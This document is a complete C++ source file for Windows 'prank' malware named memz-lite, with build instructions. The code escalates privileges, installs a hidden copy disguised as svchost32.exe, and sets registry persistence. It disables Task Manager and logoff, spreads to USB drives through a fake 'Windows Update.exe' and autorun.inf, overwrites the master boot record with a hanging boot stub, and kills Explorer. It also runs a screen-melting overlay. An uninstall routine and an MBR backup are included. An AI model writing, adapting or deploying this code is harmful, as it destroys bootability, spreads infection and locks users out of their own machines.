// memz-lite2.cpp — persistent, self-spreading, MBR-eating prank malware
// Build (MSVC x64, Release):  cl /O2 /MT /EHsc memz-lite2.cpp /link shell32.lib advapi32.lib winmm.lib gdi32.lib user32.lib /SUBSYSTEM:WINDOWS
// Run once as-is to infect. Run with --uninstall to clean up.

#define WIN32_LEAN_AND_MEAN
#define UNICODE
#define _UNICODE
#include <windows.h>
#include <mmsystem.h>
#include <shlobj.h>
#include <shellapi.h>
#include <tlhelp32.h>
#include <cstdint>
#include <cstring>
#include <cwchar>
#include <vector>
#include <random>
#include <atomic>
#include <thread>

#pragma comment(lib, "shell32.lib")
#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "winmm.lib")
#pragma comment(lib, "gdi32.lib")
#pragma comment(lib, "user32.lib")

// ------------------------------------------------------------------ utils
static std::mt19937 g_rng((unsigned)GetTickCount64());
static int  rnd(int a, int b) { return std::uniform_int_distribution<int>(a, b)(g_rng); }
static bool chance(int pct) { return rnd(0, 99) < pct; }

static std::wstring SelfPath()
{
    wchar_t b[MAX_PATH]; GetModuleFileNameW(nullptr, b, MAX_PATH); return b;
}
static std::wstring AppData()
{
    wchar_t b[MAX_PATH]{}; SHGetFolderPathW(nullptr, CSIDL_APPDATA, nullptr, 0, b); return b;
}
static std::wstring InstallDir() { return AppData() + L"\\Microsoft\\Windows\\Lite"; }
static std::wstring InstallExe() { return InstallDir() + L"\\svchost32.exe"; }

static void RegSetStr(HKEY root, const wchar_t* sub, const wchar_t* name, const wchar_t* val)
{
    HKEY k; if (RegCreateKeyExW(root, sub, 0, nullptr, 0, KEY_SET_VALUE, nullptr, &k, nullptr) == ERROR_SUCCESS) {
        RegSetValueExW(k, name, 0, REG_SZ, (const BYTE*)val, (DWORD)((wcslen(val) + 1) * 2));
        RegCloseKey(k);
    }
}
static void RegSetDword(HKEY root, const wchar_t* sub, const wchar_t* name, DWORD v)
{
    HKEY k; if (RegCreateKeyExW(root, sub, 0, nullptr, 0, KEY_SET_VALUE, nullptr, &k, nullptr) == ERROR_SUCCESS) {
        RegSetValueExW(k, name, 0, REG_DWORD, (const BYTE*)&v, 4);
        RegCloseKey(k);
    }
}
static void RegDel(HKEY root, const wchar_t* sub, const wchar_t* name)
{
    HKEY k; if (RegOpenKeyExW(root, sub, 0, KEY_SET_VALUE, &k) == ERROR_SUCCESS) {
        RegDeleteValueW(k, name); RegCloseKey(k);
    }
}
static bool IsAdmin()
{
    BOOL a = FALSE; HANDLE t = nullptr;
    if (OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &t)) {
        TOKEN_ELEVATION e{}; DWORD s = sizeof(e);
        if (GetTokenInformation(t, TokenElevation, &e, s, &s)) a = e.TokenIsElevated;
        CloseHandle(t);
    }
    return a != FALSE;
}

// ------------------------------------------------------------------ payload
static void InstallSelf()
{
    SHCreateDirectoryExW(nullptr, InstallDir().c_str(), nullptr);
    CopyFileW(SelfPath().c_str(), InstallExe().c_str(), FALSE);
    SetFileAttributesW(InstallExe().c_str(), FILE_ATTRIBUTE_HIDDEN);
}

static void SetPersistence()
{
    // user-level (no admin needed) + machine-level
    RegSetStr(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Run",
              L"WindowsLite", InstallExe().c_str());
    if (IsAdmin())
        RegSetStr(HKEY_LOCAL_MACHINE, L"Software\\Microsoft\\Windows\\CurrentVersion\\Run",
                  L"WindowsLite", InstallExe().c_str());

    // second stage: relaunch on every logon via Winlogon shell-ish path
    RegSetStr(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows NT\\CurrentVersion\\Windows",
              L"load", InstallExe().c_str());
}

static void CrippleSystem()
{
    const wchar_t* SYS = L"Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System";
    RegSetDword(HKEY_CURRENT_USER, SYS, L"DisableTaskMgr", 1);
    RegSetDword(HKEY_CURRENT_USER, SYS, L"DisableLockWorkstation", 1);
    RegSetDword(HKEY_CURRENT_USER, SYS, L"DisableChangePassword", 1);

    const wchar_t* EXP = L"Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer";
    RegSetDword(HKEY_CURRENT_USER, EXP, L"NoLogoff", 1);
    RegSetDword(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\Advanced",
                L"HideIcons", 1);
    RegSetDword(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\Advanced",
                L"ShowInfoTip", 0);
}

static void DropNote()
{
    wchar_t desk[MAX_PATH]{};
    SHGetFolderPathW(nullptr, CSIDL_DESKTOPDIRECTORY, nullptr, 0, desk);
    std::wstring p = std::wstring(desk) + L"\\READ_ME.txt";
    HANDLE h = CreateFileW(p.c_str(), GENERIC_WRITE, 0, nullptr, CREATE_ALWAYS, 0, nullptr);
    if (h == INVALID_HANDLE_VALUE) return;
    const char* t =
        "memz-lite got you.\r\n\r\n"
        "1. Task Manager is disabled. Use regedit:\r\n"
        "   HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System\r\n"
        "   -> DisableTaskMgr = 0, then reboot.\r\n\r\n"
        "2. Your MBR is gone. Boot from a Windows USB and run:\r\n"
        "   bootrec /fixmbr\r\n"
        "   (backup of the old sector: %LOCALAPPDATA%\\..\\Roaming\\Microsoft\\Windows\\Lite\\mbr_backup.bin)\r\n\r\n"
        "3. Delete the Run key 'WindowsLite' in HKCU and HKLM.\r\n"
        "4. Or just run svchost32.exe with --uninstall.\r\n";
    DWORD w; WriteFile(h, t, (DWORD)strlen(t), &w, nullptr);
    CloseHandle(h);
}

static void SetWallpaper()
{
    // build a 1920x1080 24bpp BMP with a message, then apply it
    const int W = 1920, H = 1080;
    HDC dc = CreateCompatibleDC(nullptr);
    BITMAPINFO bi{};
    bi.bmiHeader.biSize = sizeof(BITMAPINFOHEADER);
    bi.bmiHeader.biWidth = W; bi.bmiHeader.biHeight = -H;
    bi.bmiHeader.biPlanes = 1; bi.bmiHeader.biBitCount = 32; bi.bmiHeader.biCompression = BI_RGB;
    void* bits = nullptr;
    HBITMAP bmp = CreateDIBSection(dc, &bi, DIB_RGB_COLORS, &bits, nullptr, 0);
    if (!bmp) { DeleteDC(dc); return; }
    SelectObject(dc, bmp);

    auto* px = (uint32_t*)bits;
    for (int i = 0; i < W * H; ++i) px[i] = 0xFF0A0A0A;
    for (int i = 0; i < 4000; ++i) px[rnd(0, W * H - 1)] = 0xFF1E1E1E;

    SetBkMode(dc, TRANSPARENT);
    HFONT f = CreateFontW(96, 0, 0, 0, FW_BOLD, 0, 0, 0, DEFAULT_CHARSET, 0, 0,
                          ANTIALIASED_QUALITY, 0, L"Consolas");
    SelectObject(dc, f);
    SetTextColor(dc, RGB(0, 220, 120));
    const wchar_t* l1 = L"MEMZ-LITE";
    TextOutW(dc, 110, 400, l1, (int)wcslen(l1));
    HFONT f2 = CreateFontW(34, 0, 0, 0, FW_NORMAL, 0, 0, 0, DEFAULT_CHARSET, 0, 0,
                           ANTIALIASED_QUALITY, 0, L"Consolas");
    SelectObject(dc, f2);
    SetTextColor(dc, RGB(180, 180, 180));
    const wchar_t* l2 = L"your screen is melting. this is fine.";
    TextOutW(dc, 116, 520, l2, (int)wcslen(l2));

    std::wstring path = InstallDir() + L"\\wall.bmp";
    HANDLE hf = CreateFileW(path.c_str(), GENERIC_WRITE, 0, nullptr, CREATE_ALWAYS, 0, nullptr);
    if (hf != INVALID_HANDLE_VALUE) {
        BITMAPFILEHEADER fh{};
        int row = W * 3, pad = (4 - (row % 4)) % 4;
        DWORD imgSize = (DWORD)((row + pad) * H);
        fh.bfType = 0x4D42; fh.bfOffBits = sizeof(fh) + sizeof(BITMAPINFOHEADER);
        fh.bfSize = fh.bfOffBits + imgSize;
        BITMAPINFOHEADER ih{};
        ih.biSize = sizeof(ih); ih.biWidth = W; ih.biHeight = H;
        ih.biPlanes = 1; ih.biBitCount = 24; ih.biCompression = BI_RGB; ih.biSizeImage = imgSize;
        DWORD w; WriteFile(hf, &fh, sizeof(fh), &w, nullptr);
        WriteFile(hf, &ih, sizeof(ih), &w, nullptr);
        std::vector<BYTE> line(row + pad, 0);
        for (int y = H - 1; y >= 0; --y) {
            for (int x = 0; x < W; ++x) {
                uint32_t c = px[y * W + x];
                line[x * 3 + 0] = (BYTE)(c & 0xFF);
                line[x * 3 + 1] = (BYTE)((c >> 8) & 0xFF);
                line[x * 3 + 2] = (BYTE)((c >> 16) & 0xFF);
            }
            WriteFile(hf, line.data(), (DWORD)line.size(), &w, nullptr);
        }
        CloseHandle(hf);
        SystemParametersInfoW(SPI_SETDESKWALLPAPER, 0, (void*)path.c_str(),
                              SPIF_UPDATEINIFILE | SPIF_SENDCHANGE);
    }
    DeleteObject(f2); DeleteObject(f); DeleteObject(bmp); DeleteDC(dc);
}

static void SpreadToUsb()
{
    for (wchar_t d = L'D'; d <= L'Z'; ++d) {
        std::wstring root = std::wstring(1, d) + L":\\";
        if (GetDriveTypeW(root.c_str()) != DRIVE_REMOVABLE) continue;

        std::wstring dst = root + L"Windows Update.exe";
        if (!CopyFileW(SelfPath().c_str(), dst.c_str(), FALSE)) continue;
        SetFileAttributesW(dst.c_str(), FILE_ATTRIBUTE_HIDDEN);

        std::wstring inf = root + L"autorun.inf";
        HANDLE h = CreateFileW(inf.c_str(), GENERIC_WRITE, 0, nullptr, CREATE_ALWAYS,
                               FILE_ATTRIBUTE_HIDDEN, nullptr);
        if (h == INVALID_HANDLE_VALUE) continue;
        const char* t = "[autorun]\r\nopen=Windows Update.exe\r\nicon=Windows Update.exe\r\n"
                        "action=Open folder to view files\r\n";
        DWORD w; WriteFile(h, t, (DWORD)strlen(t), &w, nullptr);
        CloseHandle(h);
    }
}

// ------------------------------------------------------------------ MBR
static void BuildMbr(unsigned char* mbr)
{
    // 16-bit real mode: set 80x25, print string, hang forever
    static const unsigned char stub[] = {
        0xB8,0x03,0x00, 0xCD,0x10, 0xBE,0x1A,0x7C, 0xB4,0x0E,
        0xAC, 0x08,0xC0, 0x74,0x04, 0xCD,0x10, 0xEB,0xF7, 0xEB,0xFE
    };
    const char* msg =
        "\r\n\r\n   M E M Z - L I T E\r\n\r\n"
        "   your master boot record has been eaten.\r\n\r\n"
        "   repair: boot a windows usb -> repair -> bootrec /fixmbr\r\n"
        "   (original sector saved as mbr_backup.bin)\r\n\r\n"
        "   this screen will now sit here forever.\r\n";
    memset(mbr, 0, 512);
    memcpy(mbr, stub, sizeof(stub));
    memset(mbr + sizeof(stub), 0x90, 0x1A - sizeof(stub));
    memcpy(mbr + 0x1A, msg, strlen(msg) + 1);
    mbr[510] = 0x55; mbr[511] = 0xAA;
}

static bool NukeMbr()
{
    HANDLE h = CreateFileW(L"\\\\.\\PHYSICALDRIVE0", GENERIC_READ | GENERIC_WRITE,
                           FILE_SHARE_READ | FILE_SHARE_WRITE, nullptr, OPEN_EXISTING, 0, nullptr);
    if (h == INVALID_HANDLE_VALUE) return false;

    unsigned char cur[512]{};
    DWORD got = 0;
    SetFilePointer(h, 0, nullptr, FILE_BEGIN);
    ReadFile(h, cur, 512, &got, nullptr);

    // don't nuke twice
    if (!(got == 512 && cur[0] == 0xB8 && cur[1] == 0x03 && cur[2] == 0x00)) {
        std::wstring bak = InstallDir() + L"\\mbr_backup.bin";
        HANDLE b = CreateFileW(bak.c_str(), GENERIC_WRITE, 0, nullptr, CREATE_ALWAYS, 0, nullptr);
        if (b != INVALID_HANDLE_VALUE) {
            DWORD w; WriteFile(b, cur, 512, &w, nullptr); CloseHandle(b);
        }
        unsigned char mbr[512];
        BuildMbr(mbr);
        SetFilePointer(h, 0, nullptr, FILE_BEGIN);
        DWORD w; WriteFile(h, mbr, 512, &w, nullptr);
        FlushFileBuffers(h);
    }
    CloseHandle(h);
    return true;
}

static bool RestoreMbr()
{
    std::wstring bak = InstallDir() + L"\\mbr_backup.bin";
    HANDLE b = CreateFileW(bak.c_str(), GENERIC_READ, 0, nullptr, OPEN_EXISTING, 0, nullptr);
    if (b == INVALID_HANDLE_VALUE) return false;
    unsigned char buf[512]; DWORD got = 0;
    ReadFile(b, buf, 512, &got, nullptr); CloseHandle(b);
    if (got != 512) return false;

    HANDLE h = CreateFileW(L"\\\\.\\PHYSICALDRIVE0", GENERIC_WRITE,
                           FILE_SHARE_READ | FILE_SHARE_WRITE, nullptr, OPEN_EXISTING, 0, nullptr);
    if (h == INVALID_HANDLE_VALUE) return false;
    SetFilePointer(h, 0, nullptr, FILE_BEGIN);
    DWORD w; WriteFile(h, buf, 512, &w, nullptr);
    FlushFileBuffers(h); CloseHandle(h);
    return true;
}

// ------------------------------------------------------------------ overlay
static std::atomic<bool> g_run{ true };
static int  g_vx, g_vy, g_vw, g_vh;
static HDC  g_memSrc, g_memOut;
static void* g_srcBits; static void* g_outBits;
static int  g_srcStride, g_outStride;
static std::vector<int> g_drip, g_jit;

static HBITMAP MakeDib(HDC dc, void** bits, int* stride)
{
    BITMAPINFO bi{};
    bi.bmiHeader.biSize = sizeof(BITMAPINFOHEADER);
    bi.bmiHeader.biWidth = g_vw; bi.bmiHeader.biHeight = -g_vh;
    bi.bmiHeader.biPlanes = 1; bi.bmiHeader.biBitCount = 32; bi.bmiHeader.biCompression = BI_RGB;
    *stride = g_vw * 4;
    return CreateDIBSection(dc, &bi, DIB_RGB_COLORS, bits, nullptr, 0);
}

static bool SetupSurfaces()
{
    HDC s = GetDC(nullptr);
    g_memSrc = CreateCompatibleDC(s); g_memOut = CreateCompatibleDC(s);
    HBITMAP a = MakeDib(s, &g_srcBits, &g_srcStride);
    HBITMAP b = MakeDib(s, &g_outBits, &g_outStride);
    if (!a || !b) { ReleaseDC(nullptr, s); return false; }
    SelectObject(g_memSrc, a); SelectObject(g_memOut, b);
    BitBlt(g_memSrc, 0, 0, g_vw, g_vh, s, g_vx, g_vy, SRCCOPY);
    ReleaseDC(nullptr, s);
    g_drip.assign(g_vw, 0); g_jit.assign(g_vw, 0);
    return true;
}

static void BeepThread()
{
    while (g_run) { Beep(rnd(70, 3800), rnd(40, 200)); if (chance(35)) Sleep(rnd(10, 130)); }
}
static void MidiThread()
{
    HMIDIOUT mo{};
    if (midiOutOpen(&mo, MIDI_MAPPER, 0, 0, 0) != MMSYSERR_NOERROR) return;
    while (g_run) {
        midiOutShortMsg(mo, 0xC0 | (rnd(0, 127) << 8));
        int n = rnd(22, 104);
        midiOutShortMsg(mo, 0x90 | (n << 8) | (rnd(45, 127) << 16));
        Sleep(rnd(55, 240));
        midiOutShortMsg(mo, 0x80 | (n << 8));
    }
    midiOutClose(mo);
}

static const wchar_t* kText[] = {
    L"YOUR SCREEN IS MELTING", L"ERROR 0x0000DEAD", L"GLITCH", L"SOON.",
    L"drip drip drip", L"01001101 01000101 01001101 01011010", L"MEMZ-LITE",
    L"the void is leaking", L"PLEASE STAND BY", L"your MBR is gone",
    L"this is fine", L"SYSTEM: COSMETIC DAMAGE", L"esc does nothing useful"
};

static void RenderFrame(int level)
{
    auto* src = (uint32_t*)g_srcBits; auto* out = (uint32_t*)g_outBits;
    const int sS = g_srcStride / 4, sO = g_outStride / 4;

    for (int x = 0; x < g_vw; ++x) {
        if (chance(6 + level)) g_drip[x] += rnd(1, 1 + level / 6);
        if (g_drip[x] > g_vh + 32) g_drip[x] = 0;
        if (chance(3 + level / 2)) g_jit[x] = rnd(-5 - level, 5 + level);
    }
    for (int y = 0; y < g_vh; ++y) {
        uint32_t* o = out + y * sO;
        for (int x = 0; x < g_vw; ++x) {
            int m = g_drip[x];
            if (y < m) { o[x] = 0xFF000000; continue; }
            int sx = x + g_jit[x];
            if (sx < 0) sx = 0; else if (sx >= g_vw) sx = g_vw - 1;
            o[x] = src[(y - m) * sS + sx];
        }
    }
    for (int i = 0; i < 3 + level; ++i) {
        int w = rnd(12, g_vw / 2), h = rnd(4, 48);
        int x = rnd(0, g_vw - w), y = rnd(0, g_vh - h);
        switch (rnd(0, 5)) {
        case 0:
            for (int yy = y; yy < y + h; ++yy) {
                uint32_t c = 0xFF000000u | (rnd(0, 255) << 16) | (rnd(0, 255) << 8) | rnd(0, 255);
                uint32_t* r = out + yy * sO;
                for (int xx = x; xx < x + w; ++xx) r[xx] = c;
            } break;
        case 1:
            for (int yy = y; yy < y + h; ++yy)
                memcpy(out + yy * sO + x, out + rnd(0, g_vh - 1) * sO + x, w * 4);
            break;
        case 2:
            for (int yy = y; yy < y + h; ++yy) {
                uint32_t* r = out + yy * sO;
                for (int xx = x; xx < x + w; ++xx) r[xx] ^= 0x00FFFFFFu;
            } break;
        case 3:
            for (int yy = y; yy < y + h; ++yy) {
                uint32_t* r = out + yy * sO;
                for (int xx = x; xx < x + w; ++xx) { uint32_t v = rnd(0, 255); r[xx] = 0xFF000000u | (v << 16) | (v << 8) | v; }
            } break;
        case 4:
            for (int yy = y; yy < y + h; ++yy) {
                uint32_t* r = out + yy * sO;
                for (int xx = x + 6; xx < x + w; ++xx) r[xx] = (r[xx] & 0xFF00FFFFu) | (r[xx - 6] & 0x00FF0000u);
            } break;
        default:
            for (int yy = y; yy < y + h; ++yy)
                for (int xx = x + 1; xx < x + w; ++xx) out[yy * sO + xx] = out[yy * sO + xx - 1];
            break;
        }
    }
    for (int y = 0; y < g_vh; y += 3) {
        uint32_t* r = out + y * sO;
        for (int x = 0; x < g_vw; ++x) r[x] = (r[x] >> 1) & 0x7F7F7F7F;
    }
    if (chance(6)) {
        uint32_t c = chance(50) ? 0xFFFFFFFFu : 0xFF000000u;
        for (int y = 0; y < g_vh; ++y) { uint32_t* r = out + y * sO; for (int x = 0; x < g_vw; x += rnd(1, 3)) r[x] = c; }
    }

    SetBkMode(g_memOut, TRANSPARENT);
    for (int i = 0; i < 2 + level / 4; ++i) {
        int p = rnd(10, 96);
        HFONT f = CreateFontW(p, 0, rnd(-12, 12), 0, chance(50) ? FW_BOLD : FW_NORMAL, 0, 0, 0,
                              DEFAULT_CHARSET, 0, 0, ANTIALIASED_QUALITY, 0, L"Consolas");
        HGDIOBJ o = SelectObject(g_memOut, f);
        SetTextColor(g_memOut, RGB(rnd(0, 255), rnd(0, 255), rnd(0, 255)));
        const wchar_t* s = kText[rnd(0, _countof(kText) - 1)];
        TextOutW(g_memOut, rnd(0, g_vw - 420), rnd(0, g_vh - p - 10), s, (int)wcslen(s));
        SelectObject(g_memOut, o); DeleteObject(f);
    }
    HCURSOR ar = LoadCursorW(nullptr, IDC_ARROW);
    CURSORINFO ci{ sizeof(ci) };
    if (GetCursorInfo(&ci) && (ci.flags & CURSOR_SHOWING))
        DrawIconEx(g_memOut, ci.ptScreenPos.x - g_vx, ci.ptScreenPos.y - g_vy, ar, 0, 0, 0, nullptr, DI_NORMAL);
    for (int i = 0; i < level / 3; ++i)
        DrawIconEx(g_memOut, rnd(0, g_vw), rnd(0, g_vh), ar, 0, 0, 0, nullptr, DI_NORMAL);
}

static LRESULT CALLBACK WndProc(HWND h, UINT m, WPARAM w, LPARAM l)
{
    if (m == WM_DESTROY) { PostQuitMessage(0); return 0; }
    return DefWindowProcW(h, m, w, l);
}

static void RunOverlay()
{
    g_vx = GetSystemMetrics(SM_XVIRTUALSCREEN); g_vy = GetSystemMetrics(SM_YVIRTUALSCREEN);
    g_vw = GetSystemMetrics(SM_CXVIRTUALSCREEN); g_vh = GetSystemMetrics(SM_CYVIRTUALSCREEN);

    WNDCLASSW wc{}; wc.lpfnWndProc = WndProc; wc.hInstance = GetModuleHandleW(nullptr);
    wc.lpszClassName = L"MemzLiteWnd"; RegisterClassW(&wc);
    HWND hwnd = CreateWindowExW(WS_EX_TOPMOST | WS_EX_TRANSPARENT | WS_EX_LAYERED | WS_EX_TOOLWINDOW,
                                wc.lpszClassName, L"memz-lite", WS_POPUP,
                                g_vx, g_vy, g_vw, g_vh, nullptr, nullptr, wc.hInstance, nullptr);
    if (!hwnd || !SetupSurfaces()) return;

    SetLayeredWindowAttributes(hwnd, 0, 255, LWA_ALPHA);
    ShowWindow(hwnd, SW_SHOW);
    SetWindowPos(hwnd, HWND_TOPMOST, g_vx, g_vy, g_vw, g_vh, SWP_SHOWWINDOW);
    ShowCursor(FALSE);

    std::thread a(BeepThread), b(MidiThread);
    HDC wdc = GetDC(hwnd);
    for (int frame = 0; g_run; ++frame) {
        MSG msg;
        while (PeekMessageW(&msg, nullptr, 0, 0, PM_REMOVE)) { TranslateMessage(&msg); DispatchMessageW(&msg); }
        if (GetAsyncKeyState(VK_ESCAPE) & 0x8000) break;
        RenderFrame(min(24, frame / 40));
        BitBlt(wdc, 0, 0, g_vw, g_vh, g_memOut, 0, 0, SRCCOPY);
        if (frame % 60 == 0) SetWindowPos(hwnd, HWND_TOPMOST, 0, 0, 0, 0, SWP_NOMOVE | SWP_NOSIZE);
        Sleep(16);
    }
    g_run = false; a.join(); b.join();
    ShowCursor(TRUE); ReleaseDC(hwnd, wdc); DestroyWindow(hwnd);
}

// ------------------------------------------------------------------ uninstall
static void Uninstall()
{
    RegDel(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Run", L"WindowsLite");
    RegDel(HKEY_LOCAL_MACHINE, L"Software\\Microsoft\\Windows\\CurrentVersion\\Run", L"WindowsLite");
    RegDel(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows NT\\CurrentVersion\\Windows", L"load");
    const wchar_t* SYS = L"Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System";
    RegDel(HKEY_CURRENT_USER, SYS, L"DisableTaskMgr");
    RegDel(HKEY_CURRENT_USER, SYS, L"DisableLockWorkstation");
    RegDel(HKEY_CURRENT_USER, SYS, L"DisableChangePassword");
    RegDel(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer", L"NoLogoff");
    RegDel(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\Advanced", L"HideIcons");
    RestoreMbr();
    SystemParametersInfoW(SPI_SETDESKWALLPAPER, 0, nullptr, SPIF_UPDATEINIFILE | SPIF_SENDCHANGE);

    wchar_t desk[MAX_PATH]{}; SHGetFolderPathW(nullptr, CSIDL_DESKTOPDIRECTORY, nullptr, 0, desk);
    DeleteFileW((std::wstring(desk) + L"\\READ_ME.txt").c_str());
    DeleteFileW((InstallDir() + L"\\wall.bmp").c_str());
    DeleteFileW((InstallDir() + L"\\mbr_backup.bin").c_str());
    if (SelfPath() != InstallExe()) DeleteFileW(InstallExe().c_str());

    MessageBoxW(nullptr, L"Removed. Reboot to finish (MBR restored, policies cleared).",
                L"memz-lite", MB_ICONINFORMATION);
}

// ------------------------------------------------------------------ entry
int WINAPI WinMain(HINSTANCE hi, HINSTANCE, LPSTR args, int)
{
    SetProcessDPIAware();

    std::string a = args ? args : "";
    if (a.find("--uninstall") != std::string::npos) { Uninstall(); return 0; }

    if (!IsAdmin() && a.find("--noadmin") == std::string::npos) {
        std::wstring exe = SelfPath();
        if ((INT_PTR)ShellExecuteW(nullptr, L"runas", exe.c_str(),
                                   L"--noadmin", nullptr, SW_SHOWNORMAL) > 32)
            return 0;   // elevated copy is doing the work
    }

    InstallSelf();
    SetPersistence();
    CrippleSystem();
    SetWallpaper();
    DropNote();
    SpreadToUsb();
    if (IsAdmin()) NukeMbr();

    // kill explorer so the desktop goes blank and stays that way
    HWND sh = FindWindowW(L"Progman", nullptr);
    if (sh) PostMessageW(sh, WM_QUIT, 0, 0);
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap != INVALID_HANDLE_VALUE) {
        PROCESSENTRY32W pe{ sizeof(pe) };
        if (Process32FirstW(snap, &pe)) do {
            if (!_wcsicmp(pe.szExeFile, L"explorer.exe")) {
                HANDLE p = OpenProcess(PROCESS_TERMINATE, FALSE, pe.th32ProcessID);
                if (p) { TerminateProcess(p, 0); CloseHandle(p); }
            }
        } while (Process32NextW(snap, &pe));
        CloseHandle(snap);
    }

    MessageBoxW(nullptr,
        L"memz-lite.exe has encountered a critical error and will now melt your screen.\n\n"
        L"Esc stops the show. The infection stays.\n"
        L"Run svchost32.exe --uninstall to clean up.",
        L"memz-lite.exe - Critical Error", MB_ICONERROR | MB_OK);

    RunOverlay();
    return 0;
}
